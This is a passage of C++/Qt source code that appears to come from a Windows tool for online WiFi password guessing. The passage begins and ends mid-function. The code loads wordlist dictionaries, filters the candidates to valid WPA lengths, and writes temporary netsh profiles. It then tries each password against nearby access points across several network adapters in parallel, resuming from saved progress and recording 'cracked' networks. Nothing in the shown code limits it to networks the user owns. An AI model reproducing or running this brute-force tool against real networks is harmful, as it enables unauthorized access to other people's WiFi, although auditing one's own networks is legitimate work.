        if (t.consecutiveUnresolved >= kMaxConsecutiveUnresolved) {
            t.unreachable = true;
            const QString msg =
                QStringLiteral("连续 %1 次无握手响应（物理链路不可达）").arg(kMaxConsecutiveUnresolved);
            setTargetStatus(t, QStringLiteral("不可达(跳过)"), msg);
            emit logMessage(QStringLiteral("[警告] %1：连续 %2 次无握手响应（物理链路不可达），已自动跳过该目标以防任务卡死")
                                .arg(sid).arg(kMaxConsecutiveUnresolved));
            emit attemptFinished(QString::fromStdString(t.identity), sid,
                                 static_cast<int>(info.outcome), prog.tried, prog.total);
            emitStatus(cfg, dictName, progressText, QStringLiteral("不可达(跳过)"));
            saveProgress(cfg);
            return false;
        }
        setTargetStatus(t, QStringLiteral("待重试"), info.detail);
        emit logMessage(QStringLiteral("[警告] %1：%2（稍后重试）").arg(sid, info.detail));
    }

    emit attemptFinished(QString::fromStdString(t.identity), sid,
                         static_cast<int>(info.outcome), prog.tried, prog.total);
    emitStatus(cfg, dictName, progressText, t.progress->status);
    saveProgress(cfg);
    if (m_fatal.load() || m_progressWriteFailed.load())
        return false;
    if (info.outcome == AttemptOutcome::Hit && cfg.stopOnFirstSuccess)
        return false;
    return true;
}

void OnlineGuessRunner::runParallelPasswordOuter(
    const OnlineNetshOps& ops, const OnlineGuessConfig& cfg, const QString& dictName,
    const std::vector<QString>& ifaces,
    const std::vector<std::optional<std::string>>& unionPw)
{
    // 「一码扫全网」的并行版：外层仍然是**密码**（并集序号 k 严格递增），只把「第 k 个密码
    // 要试的那些 WiFi」分给各张网卡同时试。于是：
    //   · 发现顺序与串行完全一致（第一轮就覆盖全部 WiFi，常见弱口令能立刻命中）；
    //   · 每目标游标仍是「已处理前缀」，续跑语义不变；
    //   · 屏障只在「同一密码的多张 WiFi」之间，一轮耗时 = 最慢那张卡。
    // 代价：某张卡卡在「无法判定」（会原地重试）上时，同轮的其它卡要等它 —— 这是密码外层
    // 的天然代价，串行模式下它表现为整轮变慢。
    struct RoundTask {
        TargetRuntime* target = nullptr;
        qint64 pos = 0;
    };

    qint64 startK = LLONG_MAX;
    for (const auto& t : m_targets) {
        if (t.progress && !t.cracked && !t.unreachable && !t.isOpen
            && t.progress->cursor < static_cast<qint64>(t.unionIdx.size()))
            startK = std::min(startK, t.unionIdx[static_cast<size_t>(t.progress->cursor)]);
    }
    if (startK == LLONG_MAX)
        startK = 0;

    std::vector<RoundTask> tasks;
    std::atomic<size_t> nextTask{0};
    std::vector<std::thread> pool;
    pool.reserve(ifaces.size());
    auto lastRoundEnd = std::chrono::steady_clock::now() - std::chrono::hours(1);

    for (qint64 k = startK; k < static_cast<qint64>(unionPw.size()); ++k) {
        if (takeGapCancel() || m_fatal.load() || m_progressWriteFailed.load() || m_stopAll.load())
            break;

        // 检查是否所有目标均已解决（已猜中或候选已试完）：全部跳过则自然结束
        bool anyRemaining = false;
        for (const auto& t : m_targets) {
            if (t.authClass == AuthClass::Unsupported || t.isOpen || t.cracked || t.unreachable || !t.progress)
                continue;
            if (t.progress->cursor < static_cast<qint64>(t.unionIdx.size())) {
                anyRemaining = true;
                break;
            }
        }
        if (!anyRemaining)
            break;

        // 收集本轮任务（等价于串行的「游标落后就补齐到当前并集位置」逻辑）
        tasks.clear();
        for (auto& t : m_targets) {
            if (t.authClass == AuthClass::Unsupported || t.isOpen || t.cracked || t.unreachable || !t.progress)
                continue;
            auto& prog = *t.progress;
            qint64 pos = prog.cursor;
            if (pos >= static_cast<qint64>(t.unionIdx.size()))
                continue;
            if (t.unionIdx[static_cast<size_t>(pos)] < k) {
                while (pos < static_cast<qint64>(t.unionIdx.size())
                       && t.unionIdx[static_cast<size_t>(pos)] < k)
                    ++pos;
                prog.cursor = pos;
                if (pos >= static_cast<qint64>(t.unionIdx.size()))
                    continue;
            }
            if (t.unionIdx[static_cast<size_t>(pos)] != k)
                continue;
            tasks.push_back(RoundTask{&t, pos});
        }
        if (tasks.empty())
            continue;

        // 节流：轮与轮之间等 intervalMs（每张卡每轮各试一次，等价于串行的全局间隔）
        if (cfg.intervalMs > 0) {
            const auto target = lastRoundEnd + std::chrono::milliseconds(cfg.intervalMs);
            const auto now = std::chrono::steady_clock::now();
            if (target > now) {
                const auto remain =
                    std::chrono::duration_cast<std::chrono::milliseconds>(target - now).count();
                sleepSlice(static_cast<int>(remain));
            }
            if (m_cancel.load() || m_stopAll.load())
                break;
        }

        if (tasks.size() == 1) {
            QString bestIface = ifaces.front();
            int bestSig = -1;
            for (const auto& iface : ifaces) {
                if (tasks[0].target->target.isVisibleOn(iface.toStdString())) {
                    const int sig = tasks[0].target->target.signalOn(iface.toStdString());
                    if (sig > bestSig) {
                        bestSig = sig;
                        bestIface = iface;
                    }
                }
            }
            processPosition(ops, cfg, dictName, {bestIface}, *tasks[0].target, tasks[0].pos, false,
                            lastRoundEnd);
        } else {
            std::mutex roundMutex;
            std::vector<bool> taskClaimed(tasks.size(), false);

            auto claimRoundTask = [&](const QString& myIface) -> RoundTask* {
                std::lock_guard<std::mutex> lk(roundMutex);
                const std::string myStd = myIface.toStdString();
                // Priority 0: Exclusive to myIface
                for (size_t i = 0; i < tasks.size(); ++i) {
                    if (taskClaimed[i])
                        continue;
                    auto* tgt = tasks[i].target;
                    if (!tgt->target.isVisibleOn(myStd))
                        continue;
                    bool isExclusive = true;
                    for (const auto& oIface : ifaces) {
                        if (oIface != myIface && tgt->target.isVisibleOn(oIface.toStdString())) {
                            isExclusive = false;
                            break;
                        }
                    }
                    if (isExclusive) {
                        taskClaimed[i] = true;
                        return &tasks[i];
                    }
                }
                // Priority 1/2: Shared, best signal
                RoundTask* best = nullptr;
                int bestSig = -1;
                size_t bestIdx = 0;
                for (size_t i = 0; i < tasks.size(); ++i) {
                    if (taskClaimed[i])
                        continue;
                    auto* tgt = tasks[i].target;
                    if (!tgt->target.isVisibleOn(myStd))
                        continue;
                    const int sig = tgt->target.signalOn(myStd);
                    if (sig > bestSig) {
                        bestSig = sig;
                        best = &tasks[i];
                        bestIdx = i;
                    }
                }
                if (best) {
                    taskClaimed[bestIdx] = true;
                    return best;
                }
                return nullptr;
            };

            pool.clear();
            const size_t workers = std::min<size_t>(ifaces.size(), tasks.size());
            try {
                for (size_t wi = 0; wi < workers; ++wi) {
                    const std::vector<QString> mine{ifaces[wi]};
                    pool.emplace_back([&, mine] {
                        auto last = std::chrono::steady_clock::now() - std::chrono::hours(1);
                        for (;;) {
                            if (m_cancel.load() || m_stopAll.load() || m_fatal.load())
                                return;
                            RoundTask* tk = claimRoundTask(mine.front());
                            if (!tk)
                                return;
                            processPosition(ops, cfg, dictName, mine, *tk->target, tk->pos, false, last);
                        }
                    });
                }
            } catch (...) {
                m_fatal.store(true);
                for (auto& th : pool) {
                    if (th.joinable())
                        th.join();
                }
                throw;
            }
            for (auto& th : pool)
                th.join();
        }
        lastRoundEnd = std::chrono::steady_clock::now();
    }

    // 开放网络（不占并集序号）：与串行一致，主循环之后补一次
    for (auto& t : m_targets) {
        if (m_fatal || m_cancel.load() || m_stopAll.load())
            break;
        if (!t.isOpen || t.cracked || t.unreachable || !t.progress)
            continue;
        if (t.progress->cursor >= t.progress->total)
            continue;
        auto last = std::chrono::steady_clock::now() - std::chrono::hours(1);
        processPosition(ops, cfg, dictName, ifaces, t, 0, false, last);
        if (!t.cracked && !t.unreachable) {
            t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
            setTargetStatus(t, t.completed ? QStringLiteral("没试出来") : QStringLiteral("待重试"));
        }
    }

    // 仍「无法判定」的候选就地补一轮（顺序执行：数量很少）
    if (!m_cancel.load() && !m_fatal) {
        for (auto& t : m_targets) {
            if (t.authClass == AuthClass::Unsupported || t.isOpen || t.cracked || t.unreachable || !t.progress)
                continue;
            if (t.progress->pending.empty())
                continue;
            const auto ranges = t.progress->pending;
            t.progress->pending.clear();
            auto last = std::chrono::steady_clock::now() - std::chrono::hours(1);
            for (const auto& r : ranges) {
                const qint64 endPos = std::min(r.end, t.progress->total);
                for (qint64 pos = std::max<qint64>(0, r.start); pos < endPos; ++pos) {
                    if (m_cancel.load() || m_fatal || m_stopAll.load())
                        break;
                    if (!processPosition(ops, cfg, dictName, ifaces, t, pos, true, last))
                        break;
                }
            }
        }
    }
}

void OnlineGuessRunner::runParallel(const OnlineNetshOps& ops, const OnlineGuessConfig& cfg,
                                    const QString& dictName, const std::vector<QString>& ifaces)
{
    std::mutex schedMutex;
    std::vector<bool> claimed(m_targets.size(), false);

    auto claimNext = [&](const QString& myIface) -> TargetRuntime* {
        std::lock_guard<std::mutex> lk(schedMutex);
        const std::string myStd = myIface.toStdString();

        // Priority 0: Exclusive targets (only myIface can see it)
        for (size_t i = 0; i < m_targets.size(); ++i) {
            if (claimed[i])
                continue;
            auto& t = m_targets[i];
            if (t.authClass == AuthClass::Unsupported || !t.progress || t.cracked || t.unreachable)
                continue;
            if (!t.target.isVisibleOn(myStd))
                continue;
            bool isExclusive = true;
            for (const auto& oIface : ifaces) {
                if (oIface != myIface && t.target.isVisibleOn(oIface.toStdString())) {
                    isExclusive = false;
                    break;
                }
            }
            if (isExclusive) {
                claimed[i] = true;
                return &t;
            }
        }

        // Priority 1 & 2: Shared targets visible to myIface, ordered by signal descending
        TargetRuntime* bestTarget = nullptr;
        int bestSig = -1;
        size_t bestIdx = 0;
        for (size_t i = 0; i < m_targets.size(); ++i) {
            if (claimed[i])
                continue;
            auto& t = m_targets[i];
            if (t.authClass == AuthClass::Unsupported || !t.progress || t.cracked || t.unreachable)
                continue;
            if (!t.target.isVisibleOn(myStd))
                continue;
            const int sig = t.target.signalOn(myStd);
            if (sig > bestSig) {
                bestSig = sig;
                bestTarget = &t;
                bestIdx = i;
            }
        }
        if (bestTarget) {
            claimed[bestIdx] = true;
            return bestTarget;
        }
        return nullptr;
    };

    auto worker = [&](size_t workerIndex) {
        const std::vector<QString> mine{ifaces[workerIndex]};
        std::chrono::steady_clock::time_point last =
            std::chrono::steady_clock::now() - std::chrono::hours(1);
        for (;;) {
            if (m_cancel.load() || m_stopAll.load() || m_fatal.load())
                return;
            TargetRuntime* pT = claimNext(mine.front());
            if (!pT)
                return;
            TargetRuntime& t = *pT;
            if (t.authClass == AuthClass::Unsupported || !t.progress || t.cracked || t.unreachable)
                continue;
            const QString sid = ssidQ(t.target.ssid);
            bool alreadyFinished = false;
            {
                std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                alreadyFinished = (t.progress->cursor >= t.progress->total);
            }
            if (t.isOpen) {
                if (alreadyFinished)
                    continue;
                emit logMessage(QStringLiteral("[信息] %1：尝试无需密码的网络（%2）")
                                    .arg(sid, mine.front()));
                processPosition(ops, cfg, dictName, mine, t, 0, false, last);
                bool completed = false;
                {
                    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                    if (!t.cracked) {
                        t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
                        t.progress->completed = t.completed;
                        completed = t.completed;
                    }
                }
                if (!t.cracked) {
                    setTargetStatus(t, completed ? QStringLiteral("没试出来")
                                                 : QStringLiteral("待重试"));
                }
                continue;
            }
            if (alreadyFinished) {
                bool completed = false;
                {
                    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                    if (!t.cracked) {
                        t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
                        t.progress->completed = t.completed;
                        completed = t.completed;
                    }
                }
                if (!t.cracked) {
                    setTargetStatus(t, completed ? QStringLiteral("没试出来")
                                                 : QStringLiteral("待重试"));
                }
                continue;
            }
            emit logMessage(QStringLiteral("[信息] %1 开始尝试：%2").arg(nicCode(mine.front()), sid));
            setTargetStatus(t, QStringLiteral("%1测试中...").arg(nicDisplayName(mine.front())));
            for (;;) {
                if (m_cancel.load() || m_stopAll.load() || m_fatal.load() || t.cracked)
                    break;
                qint64 curCursor = 0;
                {
                    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                    if (t.progress->cursor >= t.progress->total)
                        break;
                    curCursor = t.progress->cursor;
                }
                if (!processPosition(ops, cfg, dictName, mine, t, curCursor, false, last))
                    break;
            }
            // 本目标的不确定候选就地重试（并行模式下不再有全局收尾重试阶段）
            std::vector<OnlinePendingRange> ranges;
            {
                std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                if (!t.cracked && !t.unreachable && !m_cancel.load() && !m_fatal.load() && t.progress->hasPending()) {
                    ranges = t.progress->pending;
                    t.progress->pending.clear();
                }
            }
            for (const auto& r : ranges) {
                qint64 total = 0;
                {
                    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                    total = t.progress->total;
                }
                const qint64 endPos = std::min(r.end, total);
                for (qint64 pos = std::max<qint64>(0, r.start); pos < endPos; ++pos) {
                    if (m_cancel.load() || m_stopAll.load() || m_fatal.load() || t.cracked)
                        break;
                    if (!processPosition(ops, cfg, dictName, mine, t, pos, true, last))
                        break;
                }
            }
            bool completed = false;
            {
                std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
                if (!t.cracked) {
                    t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
                    t.progress->completed = t.completed;
                    completed = t.completed;
                }
            }
            if (!t.cracked && !t.unreachable) {
                setTargetStatus(t, completed ? QStringLiteral("没试出来")
                                             : QStringLiteral("待重试"));
            }
        }
    };

    std::vector<std::thread> pool;
    pool.reserve(ifaces.size());
    try {
        for (size_t i = 0; i < ifaces.size(); ++i)
            pool.emplace_back(worker, i);
    } catch (...) {
        m_fatal.store(true);
        for (auto& th : pool) {
            if (th.joinable())
                th.join();
        }
        throw;
    }
    for (auto& th : pool)
        th.join();
    emit logMessage(QStringLiteral("[信息] 多网卡并行结束（%1 张网卡）").arg(ifaces.size()));
}

void OnlineGuessRunner::writeDiagnostics(const OnlineGuessConfig& cfg, const QString& reason)
{
    if (cfg.progressFile.empty() || !cfg.progressFile.has_parent_path())
        return;
    const auto dir = cfg.progressFile.parent_path();
    std::error_code ec;
    std::filesystem::create_directories(dir, ec);
    std::ofstream out(dir / L"最近一次运行.txt", std::ios::binary | std::ios::trunc);
    if (!out)
        return;
    QStringList lines;
    lines << QStringLiteral("# 在线猜密码 最近一次运行（自动生成，可随时删除）");
    lines << QStringLiteral("时间：%1").arg(nowIso());
    QStringList nics;
    for (const auto& nic : cfg.interfaces)
        nics << QString::fromStdString(nic.label());
    lines << QStringLiteral("网卡：%1（并行度 %2）")
                 .arg(nics.join(QStringLiteral(" | ")))
                 .arg(m_parallelNics);
    lines << QStringLiteral("WiFi 数：%1　候选总数：%2　真实尝试：%3　已猜中：%4")
                 .arg(cfg.targets.size())
                 .arg(m_total)
                 .arg(m_triedTotal)
                 .arg(m_crackedCount);
    lines << QStringLiteral("结束原因：%1").arg(reason);
    lines << QString();
    for (const auto& t : m_targets) {
        if (t.authClass == AuthClass::Unsupported) {
            lines << QStringLiteral("- %1（%2）　不可猜：%3")
                         .arg(ssidQ(t.target.ssid), QString::fromStdString(t.target.bssid), t.note);
            continue;
        }
        if (!t.progress)
            continue;
        lines << QStringLiteral("- %1（%2）　状态=%3　已试=%4/%5　猜中=%6　待重试=%7 条")
                     .arg(ssidQ(t.target.ssid), QString::fromStdString(t.target.bssid),
                          t.progress->status)
                     .arg(t.progress->tried)
                     .arg(t.progress->total)
                     .arg(t.cracked ? QStringLiteral("是") : QStringLiteral("否"))
                     .arg(static_cast<int>(t.progress->pending.size()));
    }
    const QByteArray text = lines.join(QLatin1Char('\n')).toUtf8();
    out.write("\xEF\xBB\xBF", 3); // BOM：记事本/旧编辑器也能正确识别 UTF-8 中文
    out.write(text.constData(), text.size());
}

void OnlineGuessRunner::run()
{
    OnlineGuessConfig cfg;
    OnlineNetshOps ops;
    {
        std::scoped_lock lk(m_mutex);
        cfg = m_config;
        if (m_hasOps) {
            ops = m_ops;
        } else {
            ops.disconnect = [this](const QString& iface) {
                NetshClient c;
                return c.run(NetshClient::disconnectArgs(iface), 25000, &m_cancel);
            };
            ops.deleteProfile = [](const QString& profileName, const QString& iface) {
                // 清理临时配置时**忽略取消**：否则 cancel 后 profile 会残留在系统里。
                NetshClient c;
                return c.run(NetshClient::deleteProfileArgs(profileName, iface), 8000, nullptr);
            };
            ops.writeProfile = [](const OnlineProfileWriteRequest& req) {
                return OnlineProfileXml::writeProfile(req.dir, req.fileName, req.profileName,
                                                      req.ssid, req.password, req.authentication,
                                                      req.encryption);
            };
            ops.addProfile = [this](const QString& absPath, const QString& iface) {
                NetshClient c;
                return c.run(NetshClient::addProfileArgs(absPath, iface), 25000, &m_cancel);
            };
            ops.connect = [this](const QString& profileName, const QString& ssid,
                                 const QString& iface) {
                NetshClient c;
                return c.run(NetshClient::connectArgs(profileName, ssid, iface), 40000, &m_cancel);
            };
            ops.showInterfaces = [this](const QString& iface) {
                NetshClient c;
                return c.run(NetshClient::showInterfacesArgs(iface), 25000, &m_cancel);
            };
        }
    }

    m_samples.clear();
    m_targets.clear();
    m_traversed = 0;
    m_total = 0;
    m_triedTotal = 0;
    m_crackedCount = 0;
    m_setupFailures = 0;
    m_statusCachePct = -1;
    m_fatal = false;
    m_progressWriteFailed = false;
    m_warnedProfileFallback = false;

    // 0. 启动校验
    if (cfg.interfaces.empty() || cfg.targets.empty() || cfg.dictPaths.empty()) {
        if (cfg.interfaces.empty())
            emit logMessage(QStringLiteral("[警告] 请勾选至少一个网卡"));
        if (cfg.targets.empty())
            emit logMessage(QStringLiteral("[警告] 请勾选至少一个 WiFi"));
        if (cfg.dictPaths.empty())
            emit logMessage(QStringLiteral("[警告] 请勾选至少一个字典"));
        emit logMessage(QStringLiteral("任务结束"));
        finishLocked(1, QStringLiteral("配置缺失"));
        return;
    }

    if (cfg.tempDir.empty()) {
        std::error_code ec;
        cfg.tempDir = std::filesystem::temp_directory_path(ec) / "WiFiTools";
        if (ec)
            cfg.tempDir = std::filesystem::path(L".") / "WiFiTools-temp";
    }
    {
        std::error_code ec;
        std::filesystem::create_directories(cfg.tempDir, ec);
        if (ec) {
            emit logMessage(QStringLiteral("[错误] 临时目录不可写：%1")
                                .arg(QString::fromStdWString(cfg.tempDir.wstring())));
            finishLocked(1, QStringLiteral("临时目录不可写"));
            return;
        }
    }

    // 0.5 输出目录可写性预检：跑几小时才发现写不进去最糟（P2-11）。
    {
        std::vector<std::filesystem::path> parents;
        for (const auto* f : {&cfg.progressFile, &cfg.resultFile}) {
            if (!f->empty() && f->has_parent_path())
                parents.push_back(f->parent_path());
        }
        for (const auto& parent : parents) {
            std::error_code ec;
            std::filesystem::create_directories(parent, ec);
            bool writable = !ec;
            if (writable) {
                std::error_code probeEc;
                const auto probe = parent / (L".wifitools-write-test-"
                    + std::to_wstring(QCoreApplication::applicationPid()) + L"-"
                    + std::to_wstring(std::chrono::steady_clock::now().time_since_epoch().count()));
                {
                    std::ofstream probeOut(probe, std::ios::binary | std::ios::trunc);
                    writable = static_cast<bool>(probeOut);
                }
                std::filesystem::remove(probe, probeEc);
            }
            if (!writable) {
                emit logMessage(QStringLiteral("[错误] 输出目录不可写：%1")
                                    .arg(QString::fromStdWString(parent.wstring())));
                finishLocked(1, QStringLiteral("输出目录不可写"));
                return;
            }
        }
    }

    // 1. 崩溃残留的临时 profile 清理（只清「能证明车主已死」的）
    {
        const int cleaned = OnlineProfileGuard::cleanupDeadProfiles(
            cfg.tempDir, [&ops](const QString& name, const QString& nic) {
                if (ops.deleteProfile)
                    ops.deleteProfile(name, nic);
            });
        if (cleaned > 0)
            emit logMessage(QStringLiteral("[信息] 清理了 %1 个上次残留的临时无线配置").arg(cleaned));
    }

    // 2. 结果存储（已猜中.txt）+ 旧密码库迁移 + 旧明文已试记录停用
    if (!cfg.resultFile.empty()) {
        if (!cfg.legacyPasswordFile.empty() && std::filesystem::exists(cfg.legacyPasswordFile)) {
            QString err;
            if (OnlineResultStore::migrateFromLegacyJson(cfg.legacyPasswordFile, cfg.resultFile,
                                                         &err)) {
                emit logMessage(QStringLiteral("[信息] 已把旧版已存密码迁移到：%1")
                                    .arg(QString::fromStdWString(cfg.resultFile.wstring())));
            } else if (!err.isEmpty()) {
                emit logMessage(QStringLiteral("[警告] 旧版已存密码迁移失败：%1").arg(err));
            }
        }
        m_results = std::make_unique<OnlineResultStore>(cfg.resultFile);
        if (m_results->status() == OnlineResultStore::LoadStatus::Corrupt) {
            emit logMessage(QStringLiteral(
                                "[错误] 已猜中文件损坏，已备份为：%1。为防覆盖数据，本次不运行。")
                                .arg(m_results->corruptBackup()));
            emit logMessage(QStringLiteral("任务结束"));
            finishLocked(1, QStringLiteral("结果文件损坏"));
            return;
        }
    }
    if (!cfg.legacyAttemptedFile.empty() && std::filesystem::exists(cfg.legacyAttemptedFile)) {
        // 旧文件明文保存了试过的密码；新版改为「每 WiFi 游标 + pending」，无法映射 → 停用不改写。
        std::error_code ec;
        const auto retired = cfg.legacyAttemptedFile;
        std::filesystem::path target = retired;
        target += L".retired";
        std::filesystem::rename(retired, target, ec);
        if (!ec) {
            emit logMessage(QStringLiteral("[信息] 旧版已试记录已停用（改为按 WiFi 断点续跑）：%1")
                                .arg(QString::fromStdWString(target.wstring())));
        } else {
            emit logMessage(QStringLiteral("[警告] 旧版已试记录停用改名失败：%1")
                                .arg(QString::fromStdString(ec.message())));
        }
    }
    if (!cfg.legacyPasswordFile.empty()) {
        const auto legacyProgress = cfg.legacyPasswordFile.parent_path() / "online_progress.json";
        if (std::filesystem::exists(legacyProgress)) {
            std::error_code ec;
            auto target = legacyProgress;
            target += L".retired";
            std::filesystem::rename(legacyProgress, target, ec);
        }
    }

    // 3. 读字典（流式；BOM 剥离；保留首尾空格——用户要原样试）
    std::vector<std::string> dictPasswords;
    std::unordered_set<std::string> seen;
    bool dictCapped = false;
    int tooLong = 0;
    int tooShort = 0;
    // 界面允许把**文件夹**当字典加进来（字典列表按 hashcat 口径把目录判为可用），
    // 但读取器只吃文件：这里先展开成文件，否则整轮会在 0 条候选上空跑并报英文错误（P2-18）。
    std::vector<std::filesystem::path> dictFiles;
    for (const auto& p : cfg.dictPaths) {
        std::error_code dirEc;
        if (std::filesystem::is_directory(p, dirEc) && !dirEc) {
            std::vector<std::filesystem::path> found;
            for (std::filesystem::recursive_directory_iterator it(p, dirEc), end;
                 !dirEc && it != end; it.increment(dirEc)) {
                std::error_code fileEc;
                if (it->is_regular_file(fileEc)) {
                    std::string ext = it->path().extension().string();
                    for (auto& c : ext)
                        c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
                    if (ext == ".txt" || ext == ".dic" || ext == ".lst" || ext == ".list"
                        || ext == ".dict" || ext == ".text" || ext == ".wordlist") {
                        found.push_back(it->path());
                    }
                }
            }
            std::sort(found.begin(), found.end());
            emit logMessage(QStringLiteral("[信息] 字典文件夹 %1：展开 %2 个文件")
                                .arg(QString::fromStdWString(p.filename().wstring()))
                                .arg(found.size()));
            for (auto& f : found)
                dictFiles.push_back(std::move(f));
        } else {
            dictFiles.push_back(p);
        }
    }
    for (const auto& p : dictFiles) {
        if (m_cancel.load())
            break;
        const QString base = QString::fromStdWString(p.filename().wstring());
        DictLineReader reader(p);
        if (!reader.isOpen()) {
            emit logMessage(QStringLiteral("[警告] 读取字典失败 %1：%2")
                                .arg(base, QString::fromStdString(reader.error())));
            continue;
        }
        size_t count = 0;
        size_t lines = 0;
        for (;;) {
            auto line = reader.next();
            if (!line.has_value())
                break;
            if ((++lines & 1023) == 0 && m_cancel.load())
                break;
            std::string raw(*line);
            // UTF-8 BOM 只在文件首行出现；剥离后首条密码才不会变成不存在的口令。
            if (lines == 1 && raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF
                && static_cast<unsigned char>(raw[1]) == 0xBB
                && static_cast<unsigned char>(raw[2]) == 0xBF) {
                raw.erase(0, 3);
            }
            std::string pw = normalizeToUtf8(raw);
            if (pw.empty())
                continue;
            const auto charCount = QString::fromUtf8(pw.data(), static_cast<qsizetype>(pw.size())).size();
            // WPA 口令最短 8 字符（64 位 hex 密钥例外）：更短的候选不可能成功，
            // 每试一次要十几秒，直接跳过并汇总提示。
            if (charCount < 8 && !OnlineProfileXml::isHexKey(pw)) {
                ++tooShort;
                continue;
            }
            // WPA 口令上限 63 字符（64 位 hex 除外）；再长的候选 100% 连不上，直接跳过。
            if (charCount > 63 && !OnlineProfileXml::isHexKey(pw)) {
                ++tooLong;
                continue;
            }
            if (seen.find(pw) != seen.end())
                continue;
            if (dictPasswords.size() >= kMaxPasswords) {
                dictCapped = true;
                break;
            }
            seen.insert(pw);
            dictPasswords.push_back(std::move(pw));
            ++count;
        }
        emit logMessage(QStringLiteral("[信息] 读取字典 %1：%2 条有效密码").arg(base).arg(count));
        if (dictCapped) {
            emit logMessage(QStringLiteral(
                "[警告] 字典超过 %1 条上限，已截断（后续行不会尝试）").arg(kMaxPasswords));
            break;
        }
    }
    if (tooLong > 0)
        emit logMessage(QStringLiteral("[警告] 跳过 %1 条超长候选（>63 字符且非 64 位 hex）")
                            .arg(tooLong));
    if (tooShort > 0)
        emit logMessage(QStringLiteral("[警告] 跳过 %1 条过短候选（不足 8 位且非 64 位 hex）")
                            .arg(tooShort));
    if (m_cancel.load()) {
        emit logMessage(QStringLiteral("任务结束"));
        finishLocked(1, QStringLiteral("已取消"));
        return;
    }
    const QString dictName = dictLabel(cfg.dictPaths);

    // 4. 目标分类（第零步：接上 classify）
    struct PendingBuild {
        OnlineGuessTarget target;
        AuthClass cls;
        std::string identity;
        bool isOpen = false;
    };
    std::vector<PendingBuild> builds;
    for (const auto& t : cfg.targets) {
        const AuthClass cls = OnlineProfileXml::classify(t.authentication, t.encryption);
        builds.push_back({t, cls, t.identity(), cls == AuthClass::Open});
    }

    // 5. 进度存储（v2：每 BSSID 游标）
    m_progress = std::make_unique<OnlineProgressStore>(cfg.progressFile);
    const OnlineProgressStore::LoadResult loaded = m_progress->status();
    if (loaded == OnlineProgressStore::LoadResult::LegacyV1) {
        emit logMessage(QStringLiteral(
            "[警告] 检测到旧版进度文件（全局单一计数），无法映射为每 WiFi 游标，本次从头开始"
            "（旧文件将被新版覆盖）"));
    } else if (loaded == OnlineProgressStore::LoadResult::Corrupt) {
        emit logMessage(QStringLiteral(
                            "[错误] 进度文件损坏，已备份为：%1，本次从头开始")
                            .arg(m_progress->corruptBackup()));
    }
    m_fingerprint = progressFingerprint(cfg);
    if (loaded == OnlineProgressStore::LoadResult::V2
        && !m_progress->fingerprintMatches(m_fingerprint)) {
        emit logMessage(QStringLiteral("[信息] 字典/目标/循环顺序已变化，上次进度作废，本次从头开始"));
        m_progress->clear();
    }
    m_progress->setFingerprint(m_fingerprint);

    // 6. 构建候选（按目标）+ 全局密码并集（passwordOuter 用）
    //    并集顺序固定为「全部目标的已存密码」→「全部字典密码」，这样每个目标的
    //    unionIdx 都严格升序（passwordOuter 才能用单调游标跳过）。
    std::vector<std::optional<std::string>> unionPw;
    std::unordered_map<std::string, qint64> unionPos;
    auto addUnion = [&](const std::string& pw) -> qint64 {
        const auto it = unionPos.find(pw);
        if (it != unionPos.end())
            return it->second;
        const qint64 idx = static_cast<qint64>(unionPw.size());
        unionPw.push_back(pw);
        unionPos.emplace(pw, idx);
        return idx;
    };

    // 6.1 已存密码先占位（按目标顺序）
    std::vector<std::optional<std::string>> savedOf(builds.size());
    for (size_t i = 0; i < builds.size(); ++i) {
        if (builds[i].cls != AuthClass::Psk || !m_results)
            continue;
        savedOf[i] = m_results->passwordFor(builds[i].identity, builds[i].target.ssid);
        if (savedOf[i].has_value())
            addUnion(*savedOf[i]);
    }
    // 6.2 字典密码
    std::vector<qint64> dictUnionIdx(dictPasswords.size(), -1);
    for (size_t i = 0; i < dictPasswords.size(); ++i)
        dictUnionIdx[i] = addUnion(dictPasswords[i]);

    // 6.3 每个目标的候选 + 并集序号（升序）
    m_targets.reserve(builds.size());
    for (size_t bi = 0; bi < builds.size(); ++bi) {
        const auto& b = builds[bi];
        TargetRuntime t;
        t.target = b.target;
        t.identity = b.identity;
        t.authClass = b.cls;
        t.isOpen = b.isOpen;
        if (b.cls == AuthClass::Unsupported) {
            t.note = QString::fromStdString(
                OnlineProfileXml::unsupportedReason(b.target.authentication));
            emit logMessage(QStringLiteral("[警告] 跳过 %1：%2，不会尝试任何密码")
                                .arg(ssidQ(b.target.ssid), t.note));
            m_targets.push_back(std::move(t));
            continue;
        }
        if (t.isOpen) {
            t.candidates.emplace_back(std::nullopt);
        } else {
            if (savedOf[bi].has_value()) {
                t.candidates.push_back(savedOf[bi]);
                t.unionIdx.push_back(unionPos[*savedOf[bi]]);
            }
            for (size_t di = 0; di < dictPasswords.size(); ++di) {
                if (savedOf[bi].has_value() && *savedOf[bi] == dictPasswords[di])
                    continue;
                t.candidates.push_back(dictPasswords[di]);
                t.unionIdx.push_back(dictUnionIdx[di]);
            }
        }
        m_targets.push_back(std::move(t));
    }
    // 7. 进度条目初始化 / 续跑
    for (auto& t : m_targets) {
        if (t.authClass == AuthClass::Unsupported) {
            emit targetStatusChanged(QString::fromStdString(t.identity), ssidQ(t.target.ssid),
                                     QStringLiteral("不可猜"), 0, 0, t.note);
            continue;
        }
        t.progress = &m_progress->ensure(t.identity, t.target.ssid, t.target.bssid);
        t.progress->total = static_cast<qint64>(t.candidates.size());
        // P1-7: 必须精确匹配当前 AP 身份（BSSID 或当无 BSSID 时的 SSID）；
        // 旧库迁移来的 SSID-only 记录仅作为候选 0 优先尝试，不能直接将其它同名 AP 标记为 savedCracked 跳过真试
        const bool savedCracked =
            m_results && m_results->hasExact(t.identity);
        t.cracked = savedCracked;
        t.progress->cracked = savedCracked;

        const bool resumeThis = cfg.resumeEnabled && m_progress->status()
            == OnlineProgressStore::LoadResult::V2;
        if (resumeThis) {
